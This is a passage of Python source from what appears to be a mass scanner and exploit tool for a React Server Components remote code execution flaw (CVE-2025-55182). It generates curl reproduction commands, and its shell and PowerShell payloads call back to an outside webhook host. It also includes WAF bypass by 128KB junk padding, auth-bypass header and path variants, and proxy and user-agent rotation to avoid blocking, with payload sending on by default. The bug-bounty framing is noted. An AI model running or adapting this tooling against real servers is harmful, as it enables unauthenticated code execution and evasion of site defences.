        escaped_body = body.replace("'", "'\\''")

        # Build header arguments
        header_args = []
        for key, value in headers.items():
            header_args.append(f"-H '{key}: {value}'")

        headers_str = ' '.join(header_args)

        # For WAF bypass, note that body contains junk prefix
        if waf_bypass:
            comment = "# NOTE: Body contains 128KB junk data prefix for WAF bypass\n"
        else:
            comment = ""

        curl_cmd = f"""{comment}curl -X POST '{url}' \\
  {headers_str} \\
  --data-raw $'{escaped_body}'"""

        return curl_cmd

    def _generate_reproduction_steps(self, url, headers, payload_data, payload_name,
                                      response, rce_check, callback_url, waf_bypass=False):
        """Generate step-by-step reproduction instructions for bug bounty analysts"""

        verification_method = rce_check.get('method', 'unknown')
        evidence = rce_check.get('evidence', 'N/A')

        # Determine what the payload does
        if 'unix_shell' in payload_name:
            payload_desc = 'Unix shell command execution via sh -c'
            payload_command = 'sh -c "result=$((41*271)); curl -s <CALLBACK>?r=$result"'
            expected_calc = '41 * 271 = 11111'
        elif 'windows_powershell' in payload_name:
            payload_desc = 'Windows PowerShell command execution'
            payload_command = 'powershell -c "$r=41*271; Invoke-WebRequest -Uri \'<CALLBACK>?r=$r\'"'
            expected_calc = '41 * 271 = 11111'
        elif 'lachlan_simple' in payload_name:
            payload_desc = 'React Flight protocol exploitation via Function constructor gadget'
            payload_command = 'JavaScript: fetch("<CALLBACK>?poc=lachlan_simple&r=" + (41*271))'
            expected_calc = '41 * 271 = 11111'
        elif 'webpack' in payload_name:
            payload_desc = 'Webpack-specific gadget chain exploitation'
            payload_command = 'JavaScript: fetch("<CALLBACK>?poc=webpack&r=" + (41*271))'
            expected_calc = '41 * 271 = 11111'
        else:
            payload_desc = 'RCE payload'
            payload_command = 'Custom payload'
            expected_calc = '41 * 271 = 11111'

        steps = f"""
================================================================================
REPRODUCTION STEPS FOR BUG BOUNTY ANALYST
================================================================================

VULNERABILITY: CVE-2025-55182 - React Server Components Remote Code Execution
TARGET URL: {url}
PAYLOAD TYPE: {payload_name}
VERIFIED: {verification_method}

--------------------------------------------------------------------------------
STEP 1: UNDERSTAND THE VULNERABILITY
--------------------------------------------------------------------------------
This vulnerability exploits unsafe deserialization in React Server Components
(RSC). The server processes the "1_$ACTION_ID" field in multipart form data
without proper sanitization, allowing arbitrary code execution.

Affected: React 19.0.0, 19.1.0, 19.1.1, 19.2.0 (and frameworks using RSC)
CVSSv3: 10.0 CRITICAL

--------------------------------------------------------------------------------
STEP 2: SET UP CALLBACK VERIFICATION (RECOMMENDED)
--------------------------------------------------------------------------------
1. Go to https://webhook.site and create a new webhook
2. Copy your unique URL (e.g., https://webhook.site/abc-123-def)
3. This will receive the callback when the payload executes

--------------------------------------------------------------------------------
STEP 3: PREPARE THE REQUEST
--------------------------------------------------------------------------------
The exploit sends a POST request with these key elements:

TARGET ENDPOINT: {url}

REQUIRED HEADERS:
  Content-Type: {headers.get('Content-Type', 'multipart/form-data')}
  Next-Action: x
  Accept: */*

PAYLOAD MECHANISM:
  {payload_desc}

PAYLOAD COMMAND:
  {payload_command}

EXPECTED CALCULATION:
  {expected_calc}

--------------------------------------------------------------------------------
STEP 4: MANUAL VERIFICATION PROCESS
--------------------------------------------------------------------------------
To manually confirm this vulnerability on your site, follow these steps:

1. SET UP CALLBACK VERIFICATION:
   a. Visit https://webhook.site
   b. Copy your unique webhook URL (e.g., https://webhook.site/abc-123-def)
   c. Replace <CALLBACK> in the payload below with your webhook URL

2. PREPARE THE PAYLOAD:
   The payload executes: 41 * 271 = 11111
   This calculation result will appear in:
   - X-Action-Redirect header (if present)
   - Response body
   - Your webhook callback URL parameter (?r=11111)

3. SEND THE REQUEST:
   Use the curl command provided below, or use any HTTP client (Burp Suite, 
   Postman, etc.) with the same headers and body.

4. VERIFY THE RESULTS:
   a. Check response headers for: X-Action-Redirect: /login?a=11111
   b. Check response body for the number "11111" (not from request echo)
   c. Check your webhook.site for incoming request with ?r=11111 parameter

--------------------------------------------------------------------------------
STEP 5: CURL COMMAND FOR REPRODUCTION
--------------------------------------------------------------------------------
"""
        if waf_bypass:
            steps += f"""
NOTE: WAF bypass was required - the body includes 128KB of random junk data
prepended to the payload. This bypasses WAF inspection buffers.

{self._generate_curl_command(url, headers, payload_data['body'], waf_bypass)}
"""
        else:
            steps += f"""
{self._generate_curl_command(url, headers, payload_data['body'], waf_bypass)}
"""

        steps += f"""
--------------------------------------------------------------------------------
STEP 6: VERIFY EXPLOITATION
--------------------------------------------------------------------------------
Verification method used: {verification_method.upper()}
Evidence: {evidence}

MANUAL VERIFICATION CHECKLIST:

✓ 1. X-Action-Redirect Header Check:
   - Inspect response headers
   - Look for: X-Action-Redirect: /login?a=11111
   - The "11111" is the result of 41*271, proving code execution
   - If this header is present, RCE is confirmed

✓ 2. Response Body Analysis:
   - Search response body for the number "11111"
   - Ensure it's not just echoed from the request
   - The calculation result in the body proves server-side execution

✓ 3. Callback Verification (MOST DEFINITIVE):
   - Check your webhook.site dashboard
   - Look for incoming GET request
   - URL parameter should contain: ?r=11111
   - This proves the server executed: $((41*271)) = 11111
   - Timestamp confirms when the code executed

✓ 4. Network Logs:
   - Check server logs for the POST request to {url}
   - Verify the request was processed
   - Look for any error messages or unusual activity

--------------------------------------------------------------------------------
STEP 6: DOCUMENT EVIDENCE
--------------------------------------------------------------------------------
For your bug bounty report, capture:

1. Screenshot of the HTTP request/response
2. Screenshot of webhook.site showing the callback
3. The curl command used (provided above)
4. Response headers showing X-Action-Redirect (if present)

--------------------------------------------------------------------------------
RESPONSE RECEIVED
--------------------------------------------------------------------------------
HTTP Status: {response.status_code}
Relevant Headers:
"""
        # Add relevant response headers
        for header in ['X-Action-Redirect', 'Content-Type', 'Server', 'X-Powered-By']:
            if header in response.headers:
                steps += f"  {header}: {response.headers[header]}\n"

        steps += f"""
--------------------------------------------------------------------------------
IMPACT STATEMENT
--------------------------------------------------------------------------------
This vulnerability allows unauthenticated remote code execution on the server.
An attacker can:
- Execute arbitrary system commands
- Read/write files on the server
- Pivot to internal networks
- Exfiltrate sensitive data
- Deploy malware or ransomware

CVSS 3.1 Score: 10.0 (CRITICAL)
- Attack Vector: Network
- Attack Complexity: Low
- Privileges Required: None
- User Interaction: None
- Scope: Changed
- Confidentiality: High
- Integrity: High
- Availability: High

--------------------------------------------------------------------------------
REMEDIATION
--------------------------------------------------------------------------------
1. Upgrade React to patched version (19.0.1+, 19.1.2+, or 19.2.1+)
2. Upgrade Next.js to patched version (15.0.5+, 15.1.9+, etc.)
3. Implement WAF rules to block malicious RSC payloads
4. Add input validation for server action parameters

================================================================================
"""
        return steps


def mask_credentials(url):
    """Mask credentials in proxy URL for safe logging"""
    if not url:
        return url
    try:
        # Parse URL to find credentials
        if '@' in url:
            # Format: http://user:pass@host:port
            protocol_end = url.find('://') + 3 if '://' in url else 0
            at_pos = url.find('@')
            if at_pos > protocol_end:
                masked = url[:protocol_end] + '****:****' + url[at_pos:]
                return masked
        return url
    except Exception:
        return url[:30] + '...' if len(url) > 30 else url


def mask_api_key(api_key):
    """Mask API key for safe logging (shows first 4 and last 4 chars)"""
    if not api_key:
        return api_key
    if len(api_key) <= 8:
        return '****'
    return api_key[:4] + '****' + api_key[-4:]


# Expanded User-Agent list for rotation
USER_AGENTS = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Safari/605.1.15',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:120.0) Gecko/20100101 Firefox/120.0',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36',
    'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:121.0) Gecko/20100101 Firefox/121.0',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0'
]


def generate_auth_bypass_attempts(base_url, endpoint):
    """
    Generate various auth bypass attempts for testing RSC endpoints.
    Returns list of (description, method, url, extra_headers) tuples.
    Adapted from math_poc.py for use in scanning.
    """
    from urllib.parse import urlparse
    parsed = urlparse(base_url)
    host = parsed.netloc
    scheme = parsed.scheme

    bypasses = []

    # === PATH MANIPULATION ===
    path_variations = [
        (f"{endpoint}/", "Trailing slash"),
        (f"{endpoint}.", "Trailing dot"),
        (f"{endpoint}%00", "Null byte"),
        (f"{endpoint}%20", "Trailing space (encoded)"),
        (f"//{endpoint}", "Double slash prefix"),
        (f"{endpoint}//", "Double slash suffix"),
        (f"{endpoint}/.", "Slash-dot suffix"),
        (f"{endpoint}..;/", "Path traversal semicolon"),
        (f"{endpoint}%2f", "Encoded slash suffix"),
        (endpoint.upper(), "Uppercase path"),
        (endpoint.replace('_', '%5f'), "Encoded underscore"),
        (f"{endpoint}?", "Empty query string"),
        (f"{endpoint}#", "Empty fragment"),
        (f"{endpoint};", "Semicolon suffix"),
    ]

    for path, desc in path_variations:
        url = f"{scheme}://{host}{path}"
        bypasses.append((f"Path: {desc}", "POST", url, {}))

    # === METHOD VARIATION ===
    base_test_url = f"{scheme}://{host}{endpoint}"
    for method in ["GET", "PUT", "PATCH", "OPTIONS"]:
        bypasses.append((f"Method: {method}", method, base_test_url, {}))

    # === HEADER INJECTION (Reverse Proxy Bypass) ===
    header_bypasses = [
        {"X-Original-URL": endpoint},
        {"X-Rewrite-URL": endpoint},
        {"X-Forwarded-For": "127.0.0.1"},
        {"X-Forwarded-Host": "localhost"},
        {"X-Real-IP": "127.0.0.1"},
        {"X-Custom-IP-Authorization": "127.0.0.1"},
        {"X-Forwarded-For": "127.0.0.1", "X-Forwarded-Host": "localhost"},
        {"Host": "localhost"},
        {"X-Host": "localhost"},
        {"X-Forwarded-Server": "localhost"},
        {"X-HTTP-Host-Override": "localhost"},
        {"Forwarded": "for=127.0.0.1;host=localhost"},
    ]

    for headers in header_bypasses:
        header_desc = ", ".join(f"{k}={v}" for k, v in headers.items())
        bypasses.append((f"Header: {header_desc[:50]}", "POST", base_test_url, headers))

    # === CONTENT-TYPE VARIATION ===
    content_types = [
        "application/json",
        "application/x-www-form-urlencoded",
        "text/plain",
        "application/xml",
        "",  # No content-type
    ]

    for ct in content_types:
        ct_desc = ct if ct else "(none)"
        bypasses.append((f"Content-Type: {ct_desc}", "POST", base_test_url, {"Content-Type-Override": ct}))

    # === NEXT.JS SPECIFIC ===
    nextjs_headers = [
        {"Next-Action": ""},
        {"Next-Action": "__next_action__"},
        {"Next-Router-State-Tree": "[]"},
        {"RSC": "1"},
        {"Next-Router-Prefetch": "1"},
    ]

    for headers in nextjs_headers:
        header_desc = ", ".join(f"{k}={v}" for k, v in headers.items())
        bypasses.append((f"Next.js: {header_desc}", "POST", base_test_url, headers))

    # === ALTERNATIVE ENDPOINTS ===
    alt_endpoints = [
        "/api/__nextjs_action",
        "/__nextjs_original-stack-frame",
        "/_next/data/development/index.json",
        "/_next/data/BUILD_ID/index.json",
        "/api/rsc",
        "/api/invoke",
        "/_next/rsc/",
        "/_rsc",
    ]

    for alt_ep in alt_endpoints:
        url = f"{scheme}://{host}{alt_ep}"
        bypasses.append((f"Endpoint: {alt_ep}", "POST", url, {}))

    return bypasses


# Flight protocol patterns for detecting RSC responses
FLIGHT_PROTOCOL_PATTERNS = {
    r'\$L\d+': 'Lazy component reference',
    r'\$T\d+': 'Template reference',
    r'\["\$","': 'Stream format start',
    r'"createFromFetch"': 'Client deserializer',
    r'react-server-dom': 'RSC DOM package',
    r'\$undefined': 'Undefined marker',
    r'\$Sreact': 'React symbol',
    r'Symbol\(react': 'React symbol ref',
    r'react\.element': 'React element marker',
    r'react\.suspense': 'React suspense marker',
}


class ProxyManager:
    """Manages proxy rotation with health checks or single rotating endpoint"""

    def __init__(self, proxy_file=None, proxy_list=None, proxy_url=None, check_health=True):
        self.proxies = []
        self._proxy_queue = queue.Queue()  # Thread-safe queue
        self._proxy_lock = threading.Lock()  # Lock for proxy list operations
        self.dead_proxies = set()
        self._dead_lock = threading.Lock()  # Lock for dead proxies set
        self.check_health = check_health
        self.rotating_proxy = None  # Single rotating endpoint

        # Support for Webshare.io rotating proxy endpoint (easier option)
        if proxy_url:
            self.rotating_proxy = proxy_url
            print(f"[+] Using rotating proxy endpoint: {mask_credentials(proxy_url)}")
            return

        # Load proxies from file or list (backward compatibility)
        if proxy_file:
            self.load_from_file(proxy_file)
        elif proxy_list:
            self.proxies = proxy_list

        # Initialize thread-safe queue
        self._refill_queue()

        # Health check if enabled (only for proxy lists, not rotating endpoint)
        if self.check_health and self.proxies:
            print(f"[*] Checking health of {len(self.proxies)} proxies...")
            self.health_check_all()

    def _refill_queue(self):
        """Refill the proxy queue from the proxy list (thread-safe)"""
        with self._proxy_lock:
            # Clear existing queue
            while not self._proxy_queue.empty():
                try:
                    self._proxy_queue.get_nowait()
                except queue.Empty:
                    break
            # Add all proxies
            for proxy in self.proxies:
                self._proxy_queue.put(proxy)
    
    def load_from_file(self, filename):
        """Load proxies from file (Webshare.io format)"""
        try:
            with open(filename, 'r') as f:
                for line in f:
                    line = line.strip()
                    if not line or line.startswith('#'):
                        continue
                    
                    # Support multiple formats:
                    # Format 1: host:port:username:password
                    # Format 2: username:password@host:port
                    # Format 3: http://username:password@host:port
                    
                    if line.startswith('http://') or line.startswith('https://'):
                        # Format 3
                        self.proxies.append(line)
                    elif '@' in line:
                        # Format 2: username:password@host:port
                        auth, server = line.split('@')
                        proxy_url = f"http://{auth}@{server}"
                        self.proxies.append(proxy_url)
                    elif line.count(':') == 3:
                        # Format 1: host:port:username:password
                        parts = line.split(':')
                        host, port, username, password = parts
                        proxy_url = f"http://{username}:{password}@{host}:{port}"
                        self.proxies.append(proxy_url)
                    else:
                        # Assume it's already in correct format or host:port
                        if line.count(':') == 1:
                            proxy_url = f"http://{line}"
                        else:
                            proxy_url = line
                        self.proxies.append(proxy_url)
            
            print(f"[+] Loaded {len(self.proxies)} proxies from {filename}")
        
        except Exception as e:
            print(f"[!] Error loading proxies: {str(e)}")
    
    def health_check_proxy(self, proxy_url, timeout=10):
        """Check if a single proxy is alive"""
        test_urls = [
            'http://httpbin.org/ip',
            'http://api.ipify.org?format=json',
            'https://www.google.com'
        ]
        
        proxies = {
            'http': proxy_url,
            'https': proxy_url
        }
        
        for test_url in test_urls:
            try:
                response = requests.get(
                    test_url,
                    proxies=proxies,
                    timeout=timeout,
                    verify=False
                )
                
                if response.status_code == 200:
                    return True
            
            except Exception:
                continue
        
        return False
    
    def health_check_all(self):
        """Check health of all proxies (thread-safe)"""
        alive_proxies = []

        with concurrent.futures.ThreadPoolExecutor(max_workers=10) as executor:
            future_to_proxy = {
                executor.submit(self.health_check_proxy, proxy): proxy
                for proxy in self.proxies
            }

            for future in concurrent.futures.as_completed(future_to_proxy):
                proxy = future_to_proxy[future]
                try:
                    if future.result():
                        alive_proxies.append(proxy)
                        print(f"  [OK] {mask_credentials(proxy)} - OK")
                    else:
                        with self._dead_lock:
                            self.dead_proxies.add(proxy)
                        print(f"  [X] {mask_credentials(proxy)} - DEAD")
                except Exception as e:
                    with self._dead_lock:
                        self.dead_proxies.add(proxy)
                    print(f"  [X] {mask_credentials(proxy)} - ERROR: {type(e).__name__}")

        with self._proxy_lock:
            self.proxies = alive_proxies
        self._refill_queue()

        with self._dead_lock:
            dead_count = len(self.dead_proxies)
        print(f"[+] Health check complete: {len(alive_proxies)}/{len(alive_proxies) + dead_count} proxies alive")
    
    def get_proxy(self):
        """Get next proxy in rotation or return rotating endpoint (thread-safe)"""
        # If using rotating endpoint, always return the same URL (it rotates automatically)
        if self.rotating_proxy:
            return {
                'http': self.rotating_proxy,
                'https': self.rotating_proxy
            }

        # Otherwise, use proxy list rotation with thread-safe queue
        try:
            proxy = self._proxy_queue.get_nowait()
            # Put it back at the end for rotation
            self._proxy_queue.put(proxy)
            return {
                'http': proxy,
                'https': proxy
            }
        except queue.Empty:
            # Refill queue if empty
            with self._proxy_lock:
                if not self.proxies:
                    return None
            self._refill_queue()
            try:
                proxy = self._proxy_queue.get_nowait()
                self._proxy_queue.put(proxy)
                return {
                    'http': proxy,
                    'https': proxy
                }
            except queue.Empty:
                return None

    def mark_dead(self, proxy_dict):
        """Mark a proxy as dead and remove from rotation (thread-safe, not used for rotating endpoints)"""
        if not proxy_dict:
            return

        # Don't mark rotating endpoint as dead - it's managed by the service
        if self.rotating_proxy:
            return

        proxy_url = proxy_dict.get('http') or proxy_dict.get('https')

        with self._proxy_lock:
            if proxy_url in self.proxies:
                self.proxies.remove(proxy_url)
                with self._dead_lock:
                    self.dead_proxies.add(proxy_url)
                print(f"[!] Marked proxy as dead: {mask_credentials(proxy_url)}")

        # Refill the queue without the dead proxy
        self._refill_queue()


class ReactScanner:
    def __init__(self, timeout=20, threads=5, verbose=False, delay=1,
                 random_delay=True, proxy_manager=None, verify_ssl=False,
                 ca_cert=None, skip_internal=True, enable_cache=True,
                 enable_auth_bypass=True, enable_payload_test=True,
                 enable_waf_bypass=True, callback_url=None, safe_mode=False,
                 enable_cve_correlation=True, researcher=None):
        self.timeout = timeout
        self.threads = threads
        self.verbose = verbose
        self.delay = delay
        self.random_delay = random_delay
        self.proxy_manager = proxy_manager
        self.verify_ssl = verify_ssl
        self.ca_cert = ca_cert  # Path to custom CA cert bundle or directory
        self.skip_internal = skip_internal  # Skip internal domains
        self.enable_cache = enable_cache  # Enable response caching
        self.enable_auth_bypass = enable_auth_bypass  # Enable auth bypass testing on RSC endpoints
        self._request_count = 0
        self._request_count_lock = threading.Lock()

        # v2.19 - Payload testing options (aggressive by default)
        self.safe_mode = safe_mode  # Disable all active testing (indicator-only mode)
        self.enable_payload_test = enable_payload_test and not safe_mode  # Send RCE payloads
        self.enable_waf_bypass = enable_waf_bypass and not safe_mode  # WAF bypass with junk data
        self.enable_cve_correlation = enable_cve_correlation  # CVE correlation (now default ON)

        # Callback URL for RCE verification (from arg or CALLBACK_URL env var)
        self.callback_url = callback_url or os.environ.get('CALLBACK_URL')

        # Researcher handle for X-Bug-Bounty-Handle header
        self.researcher = researcher

        # Initialize PayloadTester for active RCE testing
        self.payload_tester = PayloadTester(
            callback_url=self.callback_url,
            timeout=timeout,
            researcher=researcher
        ) if self.enable_payload_test else None

        # Bandwidth optimization components
        self.response_cache = ResponseCache() if enable_cache else None
        self.dead_host_tracker = DeadHostTracker()
        self._skipped_internal = 0
        self._skipped_dead = 0
        self._cache_hits = 0
        self._auth_bypass_attempts = 0
        self._auth_bypass_successes = 0
        self._auth_bypass_blocks = 0  # Count of auth bypass attempts that were blocked
        self._waf_bypass_blocks = 0  # Count of WAF bypass attempts that were blocked
        self._detected_wafs = set()  # Set of all detected WAF types across all targets
        self._detected_cloud_providers = set()  # Set of all detected cloud providers across all targets
        self._rce_confirmed_targets = []  # Track confirmed RCE targets

    @property
    def request_count(self):
        """Thread-safe request count getter"""
        with self._request_count_lock:
            return self._request_count

    def _increment_request_count(self):
        """Thread-safe request count increment"""
        with self._request_count_lock:
            self._request_count += 1
        
    def get_random_user_agent(self):
        """Get random user agent"""
        return random.choice(USER_AGENTS)
    
    def log(self, message, level="INFO"):
        """Print log message if verbose"""
        if self.verbose or level in ["FOUND", "ERROR", "WARN"]:
            timestamp = datetime.now().strftime("%H:%M:%S")
            print(f"[{timestamp}] [{level}] {message}")
    
    def normalize_url(self, url):
        """Ensure URL has proper format"""
        url = url.strip()
        if not url.startswith(('http://', 'https://')):
            url = 'https://' + url
        return url
    
    def make_request(self, url, method='GET', use_cache=False, **kwargs):
        """Make HTTP request with proxy rotation, delays, and retries"""
        # Extract host for dead host tracking
        try:
            parsed = urlparse(url)
            host = parsed.netloc
        except Exception:
            host = url

        # Check if host is already marked as dead
        if self.dead_host_tracker.is_dead(host):
            self._skipped_dead += 1
            return None

        # Check if this is an internal domain that should be skipped
        if self.skip_internal and self.dead_host_tracker.is_internal(host):
            self._skipped_internal += 1
            self.log(f"Skipping internal domain: {host}", "INFO")
            return None

        # Check cache for GET requests
        if use_cache and method.upper() == 'GET' and self.response_cache:
            cached = self.response_cache.get(url)
            if cached:
                self._cache_hits += 1
                return cached

        # Apply delay with optional randomization
        base_delay = self.delay
        if self.random_delay:
            delay_time = base_delay + random.uniform(0, 1)
        else:
            delay_time = base_delay

        time.sleep(delay_time)

        # Get proxy if available
        proxies = None
        if self.proxy_manager:
            proxies = self.proxy_manager.get_proxy()
        
        # Set random user agent
        headers = kwargs.get('headers', {})
        headers['User-Agent'] = self.get_random_user_agent()
        kwargs['headers'] = headers
        
        # Add proxies to kwargs
        if proxies:
            kwargs['proxies'] = proxies
        
        # Set SSL verification with CA cert support
        if self.ca_cert:
            # Use custom CA certificate bundle
            kwargs['verify'] = self.ca_cert
            self.log(f"Using custom CA cert: {self.ca_cert}", "INFO")
        elif self.verify_ssl:
            kwargs['verify'] = True
        else:
            kwargs['verify'] = False
            # Suppress SSL warnings only when verification is disabled
            import urllib3
            urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

        # Set timeout
        kwargs.setdefault('timeout', self.timeout)

        # Make request with retry logic
        max_retries = 3
        for attempt in range(max_retries):
            try:
                self._increment_request_count()

                if method.upper() == 'GET':
                    response = requests.get(url, **kwargs)
                elif method.upper() == 'POST':
                    response = requests.post(url, **kwargs)
                else:
                    raise ValueError(f"Unsupported method: {method}")

                # Check for rate limiting - respect Retry-After header
                if response.status_code == 429:
                    retry_after = response.headers.get('Retry-After')
                    if retry_after:
                        try:
                            # Retry-After can be seconds or HTTP-date
                            wait_time = int(retry_after)
                        except ValueError:
                            # If it's a date, default to 60 seconds
                            wait_time = 60
                        # Cap at 5 minutes to avoid excessive waits
                        wait_time = min(wait_time, 300)
                    else:
                        wait_time = 60  # Default if no Retry-After header
                    self.log(f"Rate limited on {url}, waiting {wait_time}s...", "WARN")
                    time.sleep(wait_time)
                    continue

                # Check for PROXY-LEVEL 403 (distinct from application 403)
                # These are blocks from the proxy service itself, not the target
                if response.status_code == 403 and proxies:
                    try:
                        response_text = response.text.lower()
                        # Webshare and common proxy error indicators
                        proxy_block_indicators = [
                            'client_connect_forbidden_host',
                            'forbidden by proxy',
                            'proxy connection refused',
                            'cannot be accessed via',
                            'blocked by proxy',
                            'proxy_connection_refused',
                        ]
                        for indicator in proxy_block_indicators:
                            if indicator in response_text:
                                self.dead_host_tracker.mark_proxy_blocked(host, indicator)
                                self.log(f"PROXY BLOCKED: {host} - {indicator} (not application 403)", "WARN")
                                self._proxy_blocked_count = getattr(self, '_proxy_blocked_count', 0) + 1
                                return None  # Skip this host - proxy won't connect to it
                    except Exception:
                        pass  # If we can't read response, continue normally

                # Cache successful response if caching enabled
                if use_cache and self.response_cache and response.status_code == 200:
                    self.response_cache.set(url, response)

                return response

            except requests.exceptions.SSLError as e:
                error_str = str(e)
                # Check if this is an internal domain - fast fail without retries
                is_internal = self.dead_host_tracker.is_internal(host)

                if 'WRONG_VERSION_NUMBER' in error_str:
                    self.log(f"SSL version mismatch on {host} - likely requires VPN/internal access", "WARN")
                    if is_internal:
                        # Mark as dead immediately for internal domains
                        self.dead_host_tracker.mark_dead(host, "SSL_WRONG_VERSION")
                        self.log(f"Marked {host} as unreachable (internal domain with SSL issues)", "INFO")
                        return None
                elif 'CERTIFICATE_VERIFY_FAILED' in error_str:
                    self.log(f"SSL cert verification failed on {host} - try --ca-cert for custom CA", "WARN")
                elif 'TLSV1_ALERT_INTERNAL_ERROR' in error_str:
                    self.log(f"TLS handshake failed on {host} - may require client certificate", "WARN")
                    if is_internal:
                        self.dead_host_tracker.mark_dead(host, "TLS_INTERNAL_ERROR")
                        return None
                else:
                    self.log(f"SSL error on {host}: {error_str[:100]}", "WARN")

                if attempt < max_retries - 1:
                    time.sleep(2)
                    continue

            except requests.exceptions.ProxyError as e:
                error_str = str(e).lower()
                # Check for proxy-level blocks (Webshare forbidden host errors)
                proxy_block_indicators = [
                    'client_connect_forbidden_host',
                    'forbidden by proxy',
                    'cannot be accessed via',
                ]
                is_proxy_block = False
                for indicator in proxy_block_indicators:
                    if indicator in error_str:
                        self.dead_host_tracker.mark_proxy_blocked(host, indicator)
                        self.log(f"PROXY BLOCKED: {host} - {indicator} (host unreachable via proxy)", "WARN")
                        self._proxy_blocked_count = getattr(self, '_proxy_blocked_count', 0) + 1
                        is_proxy_block = True
                        break

                if is_proxy_block:
                    return None  # Don't retry - proxy won't connect to this host

                self.log(f"Proxy error (attempt {attempt + 1}/{max_retries})", "WARN")
                if self.proxy_manager and proxies:
                    self.proxy_manager.mark_dead(proxies)
                    proxies = self.proxy_manager.get_proxy()
                    kwargs['proxies'] = proxies

                if attempt < max_retries - 1:
                    time.sleep(2)
                    continue

            except requests.exceptions.Timeout:
                self.log(f"Timeout (attempt {attempt + 1}/{max_retries})", "WARN")
                if attempt < max_retries - 1:
                    time.sleep(2)
                    continue

            except requests.exceptions.ConnectionError as e:
                error_str = str(e)
                is_internal = self.dead_host_tracker.is_internal(host)

                # Check for connection refused - mark as dead immediately
                if 'Connection refused' in error_str or 'ConnectTimeoutError' in error_str:
                    self.log(f"Connection refused on {host} - marking as dead", "WARN")
                    self.dead_host_tracker.mark_dead(host, "CONNECTION_REFUSED")
                    return None
                elif 'WRONG_VERSION_NUMBER' in error_str or 'SSLError' in error_str:
                    self.log(f"Connection SSL error on {host} - may need VPN/internal access", "WARN")
                    if is_internal:
                        self.dead_host_tracker.mark_dead(host, "SSL_CONNECTION_ERROR")
                        return None
                elif 'Name or service not known' in error_str or 'getaddrinfo failed' in error_str:
                    self.log(f"DNS resolution failed for {host} - marking as dead", "WARN")
                    self.dead_host_tracker.mark_dead(host, "DNS_FAILED")
                    return None
                else:
                    self.log(f"Connection error on {host}: {error_str[:80]}", "WARN")

                if attempt < max_retries - 1:
                    time.sleep(2)
                    continue

            except Exception as e:
                self.log(f"Request error: {str(e)[:80]}", "WARN")
                if attempt < max_retries - 1:
                    time.sleep(2)
                    continue

        return None
    
    def detect_waf_protection(self, url):
        """
        Enhanced WAF fingerprinting - detects multiple WAF types and collects all detected WAFs
        Important because many sites now have React2Shell WAF rules
        """
        
        waf_indicators = {
            'protected': False,
            'waf_type': None,
            'waf_types_detected': [],  # List of all detected WAFs
            'note': None
        }
        
        response = self.make_request(url)
        if not response:
            return waf_indicators
        
        headers = response.headers
        headers_lower = {k.lower(): v.lower() if isinstance(v, str) else v for k, v in headers.items()}
        header_keys_lower = [k.lower() for k in headers.keys()]
        server_header = headers.get('Server', '').lower()
        all_headers_str = str(headers).lower()
        
        detected_wafs = []
        
        # Cloudflare detection
        if ('cloudflare' in server_header or 
            'cf-ray' in header_keys_lower or 
            'cf-cache-status' in header_keys_lower or
            'cf-request-id' in header_keys_lower):
            detected_wafs.append('Cloudflare')
            waf_indicators['protected'] = True
            if not waf_indicators['waf_type']:
                waf_indicators['waf_type'] = 'Cloudflare'
                waf_indicators['note'] = 'Cloudflare WAF deployed React2Shell rules (Dec 2025)'
        
        # Akamai detection
        if ('akamai' in server_header or 
            'x-akamai-transformed' in header_keys_lower or
            'akamai' in all_headers_str):
            detected_wafs.append('Akamai')
            waf_indicators['protected'] = True
            if not waf_indicators['waf_type']:
                waf_indicators['waf_type'] = 'Akamai'
                waf_indicators['note'] = 'Akamai protection available'
        
        # AWS CloudFront/WAF detection
        if ('x-amz-cf-id' in header_keys_lower or 
            'x-amz-request-id' in header_keys_lower or
            'x-amzn-trace-id' in header_keys_lower or
            'cloudfront' in server_header):
            detected_wafs.append('AWS CloudFront/WAF')
            waf_indicators['protected'] = True
            if not waf_indicators['waf_type']:
                waf_indicators['waf_type'] = 'AWS CloudFront/WAF'
                waf_indicators['note'] = 'AWS WAF has React2Shell rules (Dec 2025)'
        
        # Google Cloud Armor detection
        if (any('goog' in k for k in header_keys_lower) or
            'x-cloud-trace-context' in header_keys_lower or
            'google' in server_header):
            detected_wafs.append('Google Cloud Armor')
            waf_indicators['protected'] = True
            if not waf_indicators['waf_type']:
                waf_indicators['waf_type'] = 'Google Cloud Armor'
                waf_indicators['note'] = 'Google Cloud Armor has React2Shell rules (Dec 2025)'
        
        # Sucuri detection
        if ('x-sucuri' in all_headers_str or
            'sucuri' in server_header):
            detected_wafs.append('Sucuri')
            waf_indicators['protected'] = True
            if not waf_indicators['waf_type']:
                waf_indicators['waf_type'] = 'Sucuri'
                waf_indicators['note'] = 'Sucuri WAF protection detected'
        
        # Fastly detection
        if ('x-fastly' in header_keys_lower or
            'fastly' in server_header):
            detected_wafs.append('Fastly')
            waf_indicators['protected'] = True
            if not waf_indicators['waf_type']:
                waf_indicators['waf_type'] = 'Fastly'
                waf_indicators['note'] = 'Fastly WAF protection detected'
        
        # Imperva/Incapsula detection
        if ('x-iinfo' in header_keys_lower or
            'incapsula' in server_header or
            'imperva' in server_header):
            detected_wafs.append('Imperva/Incapsula')
            waf_indicators['protected'] = True
            if not waf_indicators['waf_type']:
                waf_indicators['waf_type'] = 'Imperva/Incapsula'
